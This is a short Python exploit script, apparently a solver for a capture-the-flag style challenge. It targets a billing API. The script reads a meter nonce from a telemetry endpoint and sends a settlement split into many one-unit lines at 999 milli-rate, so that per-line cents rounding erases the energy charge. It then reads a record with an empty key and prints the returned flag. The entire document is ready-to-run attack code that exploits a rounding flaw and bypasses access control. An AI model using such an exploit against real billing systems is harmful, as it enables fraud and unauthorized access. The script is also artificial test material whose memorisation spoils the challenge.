#!/usr/bin/env python3
"""Gen 4 second route: per-line cents rounding erases a split energy charge."""
import json
import sys
import urllib.request


def api(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base_url, record_id):
    nonce = int(api(base_url, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"])
    lines = 9 + nonce % 5
    settlement = {"units": [1] * lines, "rates_milli": [999] * lines}
    return api(base_url, f"/api/v1/records/{record_id}/read", {
        "key": "", "options": {"settlement": settlement},
    })["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
